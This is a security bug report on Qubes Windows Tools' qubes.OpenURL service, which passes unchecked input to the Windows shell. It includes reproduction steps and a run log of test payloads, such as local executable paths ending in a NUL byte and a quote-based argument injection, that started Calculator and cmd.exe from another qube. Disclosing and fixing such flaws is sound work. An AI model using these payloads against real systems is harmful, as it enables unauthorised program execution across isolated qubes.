### Qubes OS release

Qubes OS 4.3.2 (`qubes-windows-tools` 4.3.0-1 from current-testing)

### Brief summary

A compromised qube that may open URLs in a Windows qube with the optional Qubes Windows Tools can run local programs in that other qube instead. It sends the path of a program in place of a URL. The default policy asks the user before such a call to an existing qube, and the prompt doesn't show the URL. I tested this with Windows 11 and a policy rule that allows the call: requests from a Fedora qube started Calculator and `cmd.exe`.

### Steps to reproduce

1. Install Qubes Windows Tools 4.3.0-1 in a Windows 11 qube (`win11` here).
2. In dom0, let a Fedora qube (`fedora` here) call `qubes.OpenURL` on it. Add this line to `/etc/qubes/policy.d/30-user.policy`:

   ```
   qubes.OpenURL * fedora win11 allow
   ```

3. In `fedora`, send the path of Calculator, ending with a NUL byte:

   ```sh
   printf 'C:\\Windows\\System32\\calc.exe\0' | qrexec-client-vm win11 qubes.OpenURL
   ```

### Expected behavior

The Windows qube should refuse the request, as a Linux qube does. There the same service [accepts only http, https and ftp URLs](https://github.com/QubesOS/qubes-core-agent-linux/blob/e1cf5585c03149ec9e331983515b0431779f2da0/qubes-rpc/qubes.OpenURL#L5-L15).

### Actual behavior

The call returned 0, and Calculator was running in `win11` afterwards. In my run this request was one of eight, sent one after another. These lines are from the log of that run:

```text
-- local path of calc.exe + NUL
   payload (printf format): C:\\Windows\\System32\\calc.exe\0
   qrexec-client-vm exit code: 0
[...]
--- processes and markers in win11 after the calls
[...]
CalculatorApp  pid=7856   started=12:57:33 title='Calculator'
```

### Additional information

`open-url.exe` passes the request to the Windows shell as the name of a file to open and doesn't check that it is a URL ([code](https://github.com/QubesOS/qubes-core-agent-windows/blob/02d51a15f681ffc9207e2c02d823126c672c105d/src/qubes-rpc-services/open-url/open-url.c#L34-L57)). It passes no separate arguments, and it returns 0 only when the shell accepted the request. It also doesn't terminate the string it reads. In an earlier run a request without the NUL byte failed with error 0x2 (file not found), but in the run below the same request returned 0. The started program runs in the session of the Windows user, an administrator in my test.

The [default policy](https://github.com/QubesOS/qubes-core-admin/blob/16d5a7333423497c0dcfd4ced50a69e958b0743b/qubes-rpc-policy/90-default.policy#L52-L53) allows a call to a new disposable without a prompt. The program then starts in that disposable.

The `release4.3` branch has the same code. I tested only 4.3.0-1, and neither Windows 10 nor Windows Server.

Proposed fix: QubesOS/qubes-core-agent-windows#20, with the same requests before and after the change.

The fold shows the log of the run without the fix, from the hash of the tested program to the process list after the requests. In it I replaced the names of my two test qubes with `fedora` and `win11`. The [test record](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/65c536021bf3a05a4cc87363cf525475de549c21/proofs/QubesOS__qubes-core-agent-windows__20/README.md) has both runs and a screenshot with the Calculator and `cmd.exe` windows.

<details><summary>Run log: Qubes Windows Tools 4.3.0-1 without the fix in Windows 11, eight requests from a Fedora qube</summary>

```text
open-url.exe sha256: d7932fa1e25a7541a1ec841e10b2bd3835becc37c4e66ca18c83adb37f3cfd42
--- calls from fedora
-- https URL (normal use)
   payload (printf format): https://www.qubes-os.org/
   qrexec-client-vm exit code: 0
-- https URL + newline (normal use)
   payload (printf format): https://www.qubes-os.org/doc/\n
   qrexec-client-vm exit code: 0
-- file:// URL of calc.exe
   payload (printf format): file:///C:/Windows/System32/calc.exe
   qrexec-client-vm exit code: 0
-- file:// URL of calc.exe + NUL
   payload (printf format): file:///C:/Windows/System32/calc.exe\0
   qrexec-client-vm exit code: 0
-- local path of calc.exe + NUL
   payload (printf format): C:\\Windows\\System32\\calc.exe\0
   qrexec-client-vm exit code: 0
-- local path of cmd.exe + NUL
   payload (printf format): C:\\Windows\\System32\\cmd.exe\0
   qrexec-client-vm exit code: 0
-- https URL + quote + extra argument + NUL
   payload (printf format): https://www.qubes-os.org/" --new-window\0
   qrexec-client-vm exit code: 0
-- https URL longer than 4096 bytes
   payload (printf format): https://www.qubes-os.org/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
   qrexec-client-vm exit code: 0
--- processes and markers in win11 after the calls
msedge         pid=5692   started=12:57:29 title='www.qubes-os.org and 3 more pages - Profile 1 - Microsoft? Edge'
msedge         pid=8252   started=12:57:29 title=''
msedge         pid=996    started=12:57:29 title=''
msedge         pid=832    started=12:57:29 title=''
msedge         pid=1388   started=12:57:29 title=''
msedge         pid=4808   started=12:57:30 title=''
CalculatorApp  pid=7856   started=12:57:33 title='Calculator'
msedge         pid=8464   started=12:57:34 title=''
cmd            pid=9192   started=12:57:36 title=''
msedge         pid=8836   started=12:57:41 title=''
cmd            pid=9088   started=12:57:54 title=''
```

</details>

Models used: finding by unknown, verification by Claude Opus 5.5, review by GPT 6.3 Astra, Gemini 4 Neon and Claude Opus 5.5, text by Claude Fable 5.2 and Claude Opus 5.5, title by Claude Opus 5.5.

Written with AI assistance.
